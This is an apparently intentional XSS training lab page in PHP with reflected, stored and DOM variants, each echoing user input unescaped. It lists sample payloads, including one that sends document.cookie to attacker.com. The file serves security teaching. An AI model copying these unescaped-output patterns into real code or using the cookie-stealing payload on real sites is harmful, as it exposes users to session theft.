<?php
// DVPS - XSS Lab
$vuln = $_GET['vuln'] ?? 'reflected';
$search = $_GET['search'] ?? '';
$stored_comments = $_SESSION['comments'] ?? [];

if ($_POST['comment'] && $vuln === 'stored') {
    $stored_comments[] = $_POST['comment'];
    $_SESSION['comments'] = $stored_comments;
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>XSS Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>🎯 XSS Lab</h1>
        <a href="../index.php">← Back to Injection Labs</a>

        <div class="vuln-type">
            <h3>Vulnerability Type: <?= ucfirst($vuln) ?> XSS</h3>
            <p>Try these payloads:</p>
            <ul>
                <li><strong>Basic:</strong> &lt;script&gt;alert(1)&lt;/script&gt;</li>
                <li><strong>Image:</strong> &lt;img src=x onerror=alert(1)&gt;</li>
                <li><strong>Steal Cookies:</strong> &lt;script&gt;fetch('http://attacker.com/?cookie='+document.cookie)&lt;/script&gt;</li>
            </ul>
        </div>

        <div>
            <a href="?vuln=reflected">Reflected XSS</a> |
            <a href="?vuln=stored">Stored XSS</a> |
            <a href="?vuln=dom">DOM XSS</a>
        </div>

        <?php if ($vuln === 'reflected'): ?>
            <form method="GET">
                <input type="hidden" name="vuln" value="reflected">
                Search: <input type="text" name="search" value="<?= $search ?>">
                <button type="submit">Search</button>
            </form>

            <?php if ($search): ?>
                <div class="result">
                    <h3>Search Results for: <?= $search ?></h3>
                    <p>No results found for "<?= $search ?>"</p>
                </div>
            <?php endif; ?>

        <?php elseif ($vuln === 'stored'): ?>
            <form method="POST">
                <input type="hidden" name="vuln" value="stored">
                Comment: <textarea name="comment"></textarea>
                <button type="submit">Post Comment</button>
            </form>

            <div class="result">
                <h3>Comments:</h3>
                <?php foreach ($stored_comments as $comment): ?>
                    <div><?= $comment ?></div>
                    <hr>
                <?php endforeach; ?>
            </div>

        <?php elseif ($vuln === 'dom'): ?>
            <script>
                function searchDOM() {
                    const params = new URLSearchParams(window.location.search);
                    const query = params.get('search') || '';
                    document.getElementById('dom-result').innerHTML =
                        'Search results for: ' + query;
                }
                window.onload = searchDOM;
            </script>

            <form onsubmit="location.href='?vuln=dom&search='+document.getElementById('dom-search').value; return false;">
                DOM Search: <input type="text" id="dom-search" value="<?= $search ?>">
                <button type="submit">Search</button>
            </form>

            <div id="dom-result" class="result"></div>
        <?php endif; ?>
    </div>
</body>
</html>
